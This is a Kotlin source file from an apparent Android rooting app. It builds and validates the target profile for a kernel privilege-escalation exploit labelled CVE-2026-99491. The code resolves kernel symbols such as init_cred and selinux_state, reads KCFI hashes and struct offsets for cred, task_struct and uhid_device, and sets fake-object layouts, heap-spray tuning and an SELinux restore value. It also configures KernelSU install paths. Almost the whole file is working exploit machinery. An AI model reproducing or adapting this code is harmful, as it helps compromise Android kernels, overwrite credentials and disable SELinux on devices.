package com.extractkit.app

import java.math.BigInteger

/**
 * CVE-2026-99491 tracefs profile builder.
 *
 * Schema is the 105-key Aoki-Shinshi adapt/honor-fleet profile.  It replaces the
 * direct-vals private schema rather than translating into it: every selector used
 * by tracefs/uinput is derived here, and the nine retired private keys are gone.
 */
internal object TracefsProfile {
    private const val Q = "\""
    private const val CVE = "CVE-2026-99491"

    private val ADDRESSES = linkedMapOf(
        "sym_uhid_worker" to "uhid_device_add_worker",
        "sym_ihe_default" to "input_handle_events_default",
        "sym_inject_event" to "input_inject_event",
        "sym_selinux_state" to "selinux_state",
        "sym_init_cred" to "init_cred",
        "sym_per_cpu_offset" to "__per_cpu_offset",
        "sym_runqueues" to "runqueues",
        "sym_input_dev_list" to "input_dev_list",
    )

    private val INT_KEYS = listOf(
        "format", "verified", "page_size",
        "cred_site_low21", "kcfi_handle_events", "kcfi_handler_event",
        "c_off_h", "c_off_p", "c_off_d", "c_off_e", "c_off_scratch", "c_off_fake",
        "ts_off_cred", "ts_off_real_cred", "ts_off_comm", "rq_off_curr", "rq_off_idle",
        "uhid_input_buf_data_off", "uhid_waitq_head_off", "uhid_outq_off",
        "uhid_worker_off", "uhid_worker_func_off", "uhid_serial_read_base_off", "uhid_waitq_self",
        "input_dev_size", "input_dev_evbit_off", "input_dev_swbit_off", "input_dev_grab_off",
        "input_dev_event_lock_off", "input_dev_num_vals_off", "input_dev_max_vals_off",
        "input_dev_vals_off", "input_dev_absbit_off", "input_dev_absinfo_off",
        "input_dev_event_off", "input_dev_hlist_off", "input_dev_inhibited_off",
        "input_dev_id_off", "input_dev_node_off", "absinfo_size",
        "input_handle_size", "input_handle_dev_off", "input_handle_handler_off",
        "input_handle_events_off", "input_handler_event_off",
        "cred_req", "cred_bytes", "cred_uid_off", "cred_euid_off", "cred_securebits_off",
        "cred_cap_permitted_off", "cred_cap_effective_off", "cred_cap_bset_off",
        "cred_security_off", "cred_user_off", "cred_user_ns_off", "cred_rcu_off", "cred_rcu_size",
        "selinux_enforcing_off", "selinux_initialized_off", "selinux_restore_value",
        "cap_last_cap", "cap_full_mask",
        "spray_pairs", "spray_len", "spray_count", "spray_spread_ms",
        "spray_burst_min", "spray_burst_step", "spray_wait_ms", "spray_hold_wait_ms",
        "spray_fill", "spray_trigger_rounds", "spray_respray_rounds", "spray_cpu", "spray_skb_req",
        "pm_txn_get_application_info", "pm_txn_get_package_info", "pm_user_id",
    )

    private val STRING_CAPS = linkedMapOf(
        "cve" to 32, "release" to 128, "arch" to 32, "label" to 96,
        "pm_binder_lib" to 64, "pm_service" to 64, "pm_interface" to 128,
        "selinux_shell_domain" to 64, "ksu_manager" to 96, "ksu_manager_apk_root" to 96,
        "ksu_workdir" to 192, "ksu_module_name" to 64, "ksu_ksud_name" to 64,
        "ksu_ksud_path" to 192, "ksu_ksu_bin_dir" to 192, "ksu_modules_dir" to 192,
        "ksu_lib_subpath" to 96, "ksu_lib_subpath_v8a" to 96,
    )

    private val STRING_DEFAULTS = linkedMapOf(
        "pm_binder_lib" to "libbinder_ndk.so",
        "pm_service" to "package",
        "pm_interface" to "android.content.pm.IPackageManager",
        "ksu_manager" to "me.weishu.kernelsu",
        "ksu_manager_apk_root" to "/data/app",
        "selinux_shell_domain" to "u:r:shell:s0",
        "ksu_workdir" to "/data/local/tmp/ev",
        "ksu_module_name" to "kernelsu.ko",
        "ksu_ksud_name" to "ksud",
        "ksu_ksud_path" to "/data/adb/ksud",
        "ksu_ksu_bin_dir" to "/data/adb/ksu/bin",
        "ksu_modules_dir" to "/data/adb/modules",
        "ksu_lib_subpath" to "lib/arm64/libksud.so",
        "ksu_lib_subpath_v8a" to "lib/arm64-v8a/libksud.so",
    )

    private val WIDTH8 = setOf(
        "sym_uhid_worker", "sym_ihe_default", "sym_inject_event", "sym_selinux_state",
        "sym_init_cred", "sym_per_cpu_offset", "sym_runqueues", "sym_input_dev_list",
        "cred_site_low21", "kcfi_handle_events", "kcfi_handler_event", "cap_full_mask",
    )

    private fun printable(v: String): String = v.filter {
        it.isLetterOrDigit() || it in "._-+: /()@^"
    }

    private fun u32(b: ByteArray, off: Int): Long {
        if (off < 0 || off + 4 > b.size) return -1
        return ((b[off].toLong() and 255) or ((b[off + 1].toLong() and 255) shl 8) or
            ((b[off + 2].toLong() and 255) shl 16) or ((b[off + 3].toLong() and 255) shl 24))
    }

    private fun isPointer(v: Long?): Boolean =
        v != null && v != 0L && ((v ushr 48) and 0xffffL) == 0xffffL

    /**
     * First BL from prepare_creds to any cred allocator wrapper; return-address low 21 bits.
     *
     * Kernels built with slab profiling call kmem_cache_alloc_noprof (6.12 here), while
     * older 6.1/6.6 kernels call kmem_cache_alloc directly.  The tracepoint records the
     * return address inside prepare_creds, so resolve it against the real symbol names.
     */
    internal fun credSite(image: ByteArray, base: Long, symbols: Map<String, Long>): Long {
        val fn = symbols["prepare_creds"] ?: return 0L
        val targets = setOf("kmem_cache_alloc_noprof", "kmem_cache_alloc", "kmem_cache_zalloc", "__kmem_cache_alloc_node")
            .mapNotNull { symbols[it] }.toSet()
        if (targets.isEmpty()) return 0L
        var next = Long.MAX_VALUE
        for (v in symbols.values) if (v > fn && v < next) next = v
        val limit = minOf(fn + 0x4000L, next)
        var pc = fn
        while (pc + 4 <= limit) {
            val off = pc - base
            if (off < 0 || off + 4 > image.size) break
            val w = u32(image, off.toInt()).toInt()
            if ((w and -0x04000000) == -0x6C000000) {
                val dest = pc + ((w shl 6).toLong() shr 4)
                if (dest in targets) return (pc + 4) and 0x1fffffL
            }
            if ((w and 0xFFFFF800.toInt()) == 0xD65F0000.toInt()) break
            pc += 4
        }
        return 0L
    }

    fun build(
        release: String, pageSize: Int, image: ByteArray, relativeBase: Long,
        symbols: Map<String, Long>, btf: Btf?, credSiteOverride: Int = 0,
    ): WacomCalib.Built {
        val problems = ArrayList<String>()
        val notes = ArrayList<String>()
        val nums = LinkedHashMap<String, Long>()
        val addrs = LinkedHashMap<String, String>()

        fun ptr(addr: Long?) {
            if (!isPointer(addr)) problems.add("kernel symbol is missing or not a canonical VA")
        }
        fun num(k: String, v: Long?) {
            if (v == null) problems.add("cannot derive " + k)
            else if (v < 0) problems.add("negative value for " + k)
            else nums[k] = v
        }
        fun off(k: String, v: Int?) = num(k, v?.toLong())
        fun size(struct: String, k: String) = num(k, btf?.sizeOf(struct)?.toLong())
        fun boff(struct: String, member: String, k: String) =
            num(k, btf?.memberOffset(struct, member)?.toLong())
        fun direct(struct: String, member: String): Int? =
            btf?.struct(struct)?.members?.firstOrNull { it.name == member }?.byteOffset

        // --- identity and symbols ---------------------------------------------------------
        num("format", 1); num("verified", 0); num("page_size", pageSize.toLong())
        val cleanRelease = printable(release)
        if (release.isBlank() || release == "?" || cleanRelease != release ||
            release.toByteArray(Charsets.UTF_8).size >= 128 || release.any { it.isWhitespace() }) {
            problems.add("kernel release cannot be represented losslessly in the profile")
        }
        val ihe = symbols["input_handle_events_default"]?.takeIf(::isPointer)
        var iheValue = ihe
        if (iheValue == null) {
            val legacy = listOf("input_handle_event", "input_inject_event")
                .firstNotNullOfOrNull { symbols[it]?.takeIf(::isPointer) }
            iheValue = legacy
            if (legacy != null) notes.add("legacy input_pass_values has no IHE; fallback VA fills the unused handle_events slot")
            else problems.add("neither input_handle_events_default nor input_handle_event is available")
        }
        for ((key, name) in ADDRESSES) {
            val v = if (key == "sym_ihe_default") iheValue else symbols[name]
            ptr(v)
            if (v != null && isPointer(v)) addrs[key] = "0x" + java.lang.Long.toHexString(v)
        }

        // KCFI hashes exist only when the new IHE engine is present; legacy uses handler->event.
        val kcfiIhe = if (ihe != null) u32(image, (ihe - relativeBase).toInt().let { if (it == Int.MIN_VALUE) -1 else it }) else 0L
        val inject = symbols["input_inject_event"]?.takeIf(::isPointer)
        val kcfiInject = if (ihe != null && inject != null) {
            val on = inject - relativeBase
            if (on >= Int.MIN_VALUE && on <= Int.MAX_VALUE) u32(image, on.toInt()) else -1L
        } else 0L
        if (ihe == null) notes.add("legacy engine: both KCFI selectors are 0, handler->event is used")
        num("kcfi_handle_events", if (kcfiIhe < 0) { notes.add("KCFI IHE unreadable"); 0L } else kcfiIhe)
        num("kcfi_handler_event", if (kcfiInject < 0) { notes.add("KCFI inject unreadable"); 0L } else kcfiInject)
        val site = if (credSiteOverride != 0) credSiteOverride.toLong() else credSite(image, relativeBase, symbols)
        if (site == 0L) notes.add("no BL prepare_creds -> cred allocator; cred_site_low21=0 disables the kmem oracle")
        num("cred_site_low21", site)

        // --- fixed fake-object layout ----------------------------------------------------
        num("c_off_h", 512); num("c_off_p", 640); num("c_off_d", 800)
        num("c_off_e", 2400); num("c_off_scratch", 2560); num("c_off_fake", 3000)

        if (btf == null) {
            problems.add("this image carries no BTF: struct offsets cannot be derived")
        } else {
            boff("rq", "curr", "rq_off_curr"); boff("rq", "idle", "rq_off_idle")
            boff("task_struct", "cred", "ts_off_cred")
            boff("task_struct", "real_cred", "ts_off_real_cred")
            boff("task_struct", "comm", "ts_off_comm")

            size("input_dev", "input_dev_size"); size("input_handle", "input_handle_size")
            size("input_absinfo", "absinfo_size"); size("cred", "cred_bytes")
            val cr = btf.sizeOf("cred")
            num("cred_req", cr?.toLong())
            size("input_absinfo", "absinfo_size")

            boff("input_dev", "evbit", "input_dev_evbit_off")
            boff("input_dev", "swbit", "input_dev_swbit_off")
            boff("input_dev", "grab", "input_dev_grab_off")
            boff("input_dev", "event_lock", "input_dev_event_lock_off")
            boff("input_dev", "num_vals", "input_dev_num_vals_off")
            boff("input_dev", "max_vals", "input_dev_max_vals_off")
            boff("input_dev", "vals", "input_dev_vals_off")
            boff("input_dev", "absbit", "input_dev_absbit_off")
            boff("input_dev", "absinfo", "input_dev_absinfo_off")
            boff("input_dev", "event", "input_dev_event_off")
            boff("input_dev", "h_list", "input_dev_hlist_off")
            boff("input_dev", "inhibited", "input_dev_inhibited_off")
            boff("input_dev", "id", "input_dev_id_off")
            boff("input_dev", "node", "input_dev_node_off")

            boff("input_handle", "dev", "input_handle_dev_off")
            boff("input_handle", "handler", "input_handle_handler_off")
            val events = btf.memberOffset("input_handle", "handle_events")
            if (events != null) nums["input_handle_events_off"] = events.toLong()
            else { nums["input_handle_events_off"] = 40L; notes.add("legacy input_handle has no handle_events; unused slot fixed at 40") }
            boff("input_handler", "event", "input_handler_event_off")

            boff("cred", "uid", "cred_uid_off"); boff("cred", "euid", "cred_euid_off")
            boff("cred", "securebits", "cred_securebits_off")
            boff("cred", "cap_permitted", "cred_cap_permitted_off")
            boff("cred", "cap_effective", "cred_cap_effective_off")
            boff("cred", "cap_bset", "cred_cap_bset_off")
            boff("cred", "security", "cred_security_off")
            boff("cred", "user", "cred_user_off"); boff("cred", "user_ns", "cred_user_ns_off")
            val rcu = btf.memberOffset("cred", "rcu")
                ?: btf.struct("cred")?.members?.firstOrNull { it.name.isEmpty() }?.byteOffset
            off("cred_rcu_off", rcu)
            num("cred_rcu_size", if (cr != null && rcu != null) (cr - rcu).toLong() else null)

            boff("selinux_state", "enforcing", "selinux_enforcing_off")
            boff("selinux_state", "initialized", "selinux_initialized_off")

            val inputBuf = btf.memberOffset("uhid_device", "input_buf")
            val dataOff = inputBuf?.plus(6)
            off("uhid_input_buf_data_off", dataOff)
            off("uhid_waitq_head_off", btf.memberOffset("uhid_device", "head"))
            off("uhid_outq_off", btf.memberOffset("uhid_device", "outq"))
            val worker = btf.memberOffset("uhid_device", "worker")
            off("uhid_worker_off", worker)
            val func = btf.memberOffset("work_struct", "func")
            val workerFunc = if (worker != null && func != null) worker + func else null
            off("uhid_worker_func_off", workerFunc)
            val serialBase = if (dataOff != null) dataOff + 2 else null
            off("uhid_serial_read_base_off", serialBase)
            val waitq = btf.memberOffset("uhid_device", "waitq")
            val head = btf.memberOffset("wait_queue_head", "head")
            val waitqSelf = if (waitq != null && head != null) waitq + head else null
            off("uhid_waitq_self", waitqSelf)
            if (addrWaitSerialIsInvalid(workerFunc, serialBase, waitqSelf)) notes.add("UHID worker leak geometry is not 4-byte aligned")
        }
        num("selinux_restore_value", 0x100)

        // --- capability ABI ---------------------------------------------------------------
        val capVa = symbols["cap_last_cap"]
        val capOff = if (capVa != null) capVa - relativeBase else -1
        val lastCap = if (capOff >= 0 && capOff <= Int.MAX_VALUE) u32(image, capOff.toInt()) else -1L
        if (lastCap < 1 || lastCap > 62) problems.add("cap_last_cap is missing or outside 1..62")
        else {
            num("cap_last_cap", lastCap)
            nums["cap_full_mask"] = (1L shl (lastCap.toInt() + 1)) - 1
        }

        // --- upstream spray defaults (tracefs/uinput carrier, not direct-vals) -------------
        val defaults = listOf(
            "spray_pairs" to 24L, "spray_len" to 1664L, "spray_count" to 4096L,
            "spray_spread_ms" to 300L, "spray_burst_min" to 512L, "spray_burst_step" to 64L,
            "spray_wait_ms" to 0L, "spray_hold_wait_ms" to 10000L, "spray_fill" to 64L,
            "spray_trigger_rounds" to 4L, "spray_respray_rounds" to 3L, "spray_cpu" to 0L,
            "spray_skb_req" to 2048L,
        )
        for ((k, v) in defaults) nums[k] = v
        num("pm_txn_get_application_info", 9); num("pm_txn_get_package_info", 3); num("pm_user_id", 0)

        val strings = LinkedHashMap<String, String>()
        strings["cve"] = CVE; strings["release"] = release; strings["arch"] = "arm64"
        val label = "adapted from " + release
        strings["label"] = if (label.toByteArray(Charsets.UTF_8).size < 96) label else "in-app " + release.take(64)
        for ((k, v) in STRING_DEFAULTS) strings[k] = v

        // --- canonical output, same key order and types as upstream build_profile ---------
        val out = StringBuilder()
        out.append("{\n")
        val ordered = ArrayList<Pair<String, String>>()
        for (k in listOf("format", "cve", "release", "arch", "label", "verified", "page_size")) {
            ordered.add(k to if (k in nums) nums[k].toString() else Q + strings[k] + Q)
        }
        for (k in ADDRESSES.keys) ordered.add(k to (addrs[k]?.let { Q + it + Q } ?: "null"))
        for (k in INT_KEYS.drop(3)) ordered.add(k to (nums[k]?.toString() ?: "null"))
        for (k in STRING_CAPS.keys.drop(4)) {
            val v = strings[k]
            if (v == null || v.isEmpty()) problems.add("missing string " + k)
            else if (v.toByteArray(Charsets.UTF_8).size >= STRING_CAPS[k]!!) problems.add("string exceeds C buffer: " + k)
            else if (printable(v) != v) problems.add("string has non-printable characters: " + k)
            ordered.add(k to Q + (v ?: "") + Q)
        }
        for ((i, kv) in ordered.withIndex()) {
            out.append("  ").append(Q).append(kv.first).append(Q).append(": ").append(kv.second)
            out.append(if (i + 1 < ordered.size) ",\n" else "\n}\n")
        }
        val json = out.toString()
        val merged = problems.distinct().toMutableList()
        merged.addAll(validate(json).filter { it !in merged })
        return WacomCalib.Built(json, ordered.size, merged.distinct(), notes.distinct())
    }

    private fun addrWaitSerialIsInvalid(workerFunc: Int?, serialBase: Int?, waitqSelf: Int?): Boolean =
        workerFunc == null || serialBase == null || waitqSelf == null ||
            workerFunc < serialBase || ((workerFunc - serialBase) % 4 != 0) || serialBase > waitqSelf

    // ------------------------------------------------------------------------------------
    // Static validator: mirrors payload profile_validate plus adapt.py's type contract.
    // ------------------------------------------------------------------------------------
    private data class Entry(val key: String, val token: String)

    private fun entries(text: String): List<Entry> {
        val out = ArrayList<Entry>()
        var i = 0
        while (i < text.length) {
            val open = text.indexOf('"', i); if (open < 0) break
            val close = text.indexOf('"', open + 1); if (close < 0) break
            val key = text.substring(open + 1, close)
            var j = close + 1
            while (j < text.length && text[j].isWhitespace()) j++
            if (j >= text.length || text[j] != ':') { i = close + 1; continue }
            j++
            while (j < text.length && text[j].isWhitespace()) j++
            val start = j
            var end = -1
            if (j < text.length && text[j] == '"') {
                var k = j + 1
                while (k < text.length) {
                    val c = text[k]
                    if (c == '\\') k += 2
                    else if (c == '"') { k++; break } else k++
                }
                end = k
            } else {
                var k = j
                while (k < text.length && text[k] != ',' && text[k] != '}' && !text[k].isWhitespace()) k++
                end = k
            }
            if (end > start) { out.add(Entry(key, text.substring(start, end))); i = end }
            else i = close + 1
        }
        return out
    }

    fun validate(json: String): List<String> {
        val p = ArrayList<String>()
        if (json.toByteArray(Charsets.UTF_8).size > WacomCalib.MAX_PROFILE_BYTES) p.add("profile exceeds " + WacomCalib.MAX_PROFILE_BYTES + " UTF-8 bytes")
        val trimmed = json.trim()
        if (!trimmed.startsWith("{") || !trimmed.endsWith("}")) return listOf("profile is not a flat JSON object")
        if (!trimmed.startsWith("{") || !trimmed.endsWith("}") || trimmed.count { it == '{' } != 1 || trimmed.count { it == '}' } != 1) return listOf("profile is not a flat JSON object")
        val parsed = entries(json)
        if (parsed.isEmpty() || parsed.size < 105) return listOf("profile is not a complete flat JSON object")
        val m = LinkedHashMap<String, String>()
        for (e in parsed) {
            if (m.containsKey(e.key)) p.add("duplicate profile key: " + e.key) else m[e.key] = e.token
            if (e.key.toByteArray(Charsets.UTF_8).size > 95) p.add("profile key exceeds 95 bytes: " + e.key)
            if (e.token.contains('\\')) p.add("profile value contains an escape: " + e.key)
            val body = unquote(e.token)
            if (e.token.startsWith("\"") && body.toByteArray(Charsets.UTF_8).size >= 512) p.add("string exceeds C value buffer: " + e.key)
            if (e.token.startsWith("\"") && body.any { it.code < 32 || it.code == 127 }) p.add("string has control character: " + e.key)
            if (!e.token.startsWith("\"") && !Regex("0[xX][0-9a-fA-F]+|[0-9]+").matches(e.token)) p.add("profile value is not a plain decimal/hex token: " + e.key)
        }
        val known = ADDRESSES.keys + INT_KEYS + STRING_CAPS.keys
        for (k in m.keys) if (k !in known) p.add("unknown profile key: " + k)

        fun raw(k: String): String? = m[k]
        fun unsigned(k: String, quoted: Boolean): BigInteger? {
            val raw = raw(k) ?: run { p.add("missing profile key: " + k); return null }
            if (raw.startsWith("\"") != quoted) {
                p.add(k + " has the wrong JSON type"); return null
            }
            val t = unquote(raw)
            val neg = t.startsWith("-")
            if (neg) { p.add("negative value for " + k); return null }
            val re = if (quoted) Regex("0[xX][0-9a-fA-F]+") else Regex("0[xX][0-9a-fA-F]+|[0-9]+")
            if (!re.matches(t)) { p.add("bad integer token for " + k); return null }
            return try {
                BigInteger(t.removePrefix("0x").removePrefix("0X"), if (t.startsWith("0x") || t.startsWith("0X")) 16 else 10)
            } catch (e: NumberFormatException) { p.add("bad integer token for " + k); null }
        }
        fun n(k: String): Long? {
            val b = unsigned(k, false) ?: return null
            val max = if (k in WIDTH8) BigInteger("18446744073709551615") else BigInteger("4294967295")
            if (b > max) { p.add("number out of range for " + k); return null }
            return b.toLong()
        }
        fun txt(k: String): String? {
            val raw = raw(k) ?: run { p.add("missing profile key: " + k); return null }
            if (!raw.startsWith("\"")) { p.add(k + " must be a string"); return null }
            val v = unquote(raw)
            if (v.isEmpty()) p.add("empty string: " + k)
            if (v.toByteArray(Charsets.UTF_8).size >= STRING_CAPS[k]!!) p.add("value too long for " + k)
            return v
        }
        for (k in ADDRESSES.keys) {
            val b = unsigned(k, true)
            if (b != null && (b.shiftRight(48) != BigInteger("ffff", 16))) p.add(k + " must be a kernel VA")
        }
        for (k in INT_KEYS) unsigned(k, false)
        for (k in STRING_CAPS.keys) txt(k)

        fun g(k: String): Long = m[k]?.let { runCatching { BigInteger(unquote(it), if (unquote(it).startsWith("0x")) 16 else 10).toLong() }.getOrNull() } ?: 0L
        if (g("format") != 1L) p.add("format must be 1")
        val arch = txt("arch")
        if (arch != null && arch != "arm64" && arch != "aarch64") p.add("arch must be arm64 or aarch64")
        if (txt("cve") != CVE) p.add("cve must be " + CVE)
        val verified = g("verified"); if (verified != 0L && verified != 1L) p.add("verified must be 0 or 1")
        val ps = g("page_size"); if (ps < 4096 || ps > 65536) p.add("page_size out of range")
        val capLast = g("cap_last_cap"); val capMask = g("cap_full_mask")
        if (capLast < 1 || capLast > 62 || capMask != ((1L shl (capLast.toInt() + 1)) - 1L)) p.add("inconsistent cap_last_cap/cap_full_mask")
        val credBytes = g("cred_bytes")
        if (credBytes < 1 || credBytes > 256) p.add("cred_bytes out of range")
        for ((k, w) in listOf("cred_rcu_off" to g("cred_rcu_size"), "cred_security_off" to 8L, "cred_uid_off" to 4L,
            "cred_euid_off" to 4L, "cred_cap_effective_off" to 8L)) if (g(k) + w > credBytes) p.add("cred layout exceeds cred_bytes: " + k)
        val devSize = g("input_dev_size")
        if (devSize <= 0 || g("c_off_d") + devSize > 4096 || g("c_off_e") + 16 > 4096 || g("c_off_fake") + credBytes > 4096) p.add("payload layout exceeds input_buf")
        val hs = g("input_handle_size")
        if (hs <= 0 || g("input_handle_events_off") + 8 > hs || g("input_handle_dev_off") + 8 > hs || g("input_handle_handler_off") + 8 > hs) p.add("input_handle layout exceeds input_handle_size")
        val devWidths = linkedMapOf("input_dev_evbit_off" to 8L, "input_dev_swbit_off" to 8L, "input_dev_grab_off" to 8L,
            "input_dev_event_lock_off" to 4L, "input_dev_num_vals_off" to 4L, "input_dev_max_vals_off" to 4L,
            "input_dev_vals_off" to 8L, "input_dev_absbit_off" to 8L, "input_dev_absinfo_off" to 8L,
            "input_dev_event_off" to 8L, "input_dev_hlist_off" to 16L, "input_dev_inhibited_off" to 1L)
        for ((k, w) in devWidths) if (g(k) + w > devSize) p.add("input_dev field exceeds input_dev_size: " + k)
        val enf = g("selinux_enforcing_off"); val ini = g("selinux_initialized_off")
        if (ini < enf || ini >= 4) p.add("unsupported selinux_state layout")
        val dom = txt("selinux_shell_domain")
        if (dom != null && !Regex("u:r:[A-Za-z0-9_.]+:s0").matches(dom)) p.add("invalid selinux_shell_domain")
        val lib = m["pm_binder_lib"]?.let(::unquote) ?: ""
        if (lib.isNotEmpty() || !m["pm_service"].isNullOrEmpty() || !m["pm_interface"].isNullOrEmpty()) {
            if (lib.isEmpty() || m["pm_service"]?.let(::unquote).isNullOrEmpty() || m["pm_interface"]?.let(::unquote).isNullOrEmpty() ||
                g("pm_txn_get_application_info") !in 1..0xffff || g("pm_txn_get_package_info") !in 1..0xffff || g("pm_user_id") > 999)
                p.add("invalid PackageManager binder ABI values")
        }
        if (g("spray_pairs") !in 1..64 || g("spray_len") < devSize) p.add("invalid spray geometry")
        if (g("spray_burst_min") !in 32..65536 || g("spray_burst_step") !in 8..4096 || g("spray_wait_ms") > 5000 ||
            g("spray_hold_wait_ms") > 10000 || g("spray_fill") > 4096 || g("spray_trigger_rounds") !in 1..16 ||
            g("spray_respray_rounds") !in 1..64 || g("spray_cpu") > 63 || (g("spray_skb_req") != 0L && g("spray_skb_req") !in g("spray_len")..8192)) p.add("invalid reclaim knobs")
        val serial = g("uhid_serial_read_base_off"); val waitqSelf = g("uhid_waitq_self")
        if (serial > waitqSelf || (waitqSelf - serial) % 4 != 0L || g("uhid_worker_func_off") < g("uhid_worker_off") ||
            g("uhid_worker_func_off") < serial || (g("uhid_worker_func_off") - serial) % 4 != 0L) p.add("invalid uhid leak indices")
        return p.distinct()
    }

    private fun unquote(raw: String): String =
        if (raw.length >= 2 && raw.startsWith("\"") && raw.endsWith("\"")) raw.substring(1, raw.length - 1) else raw
}
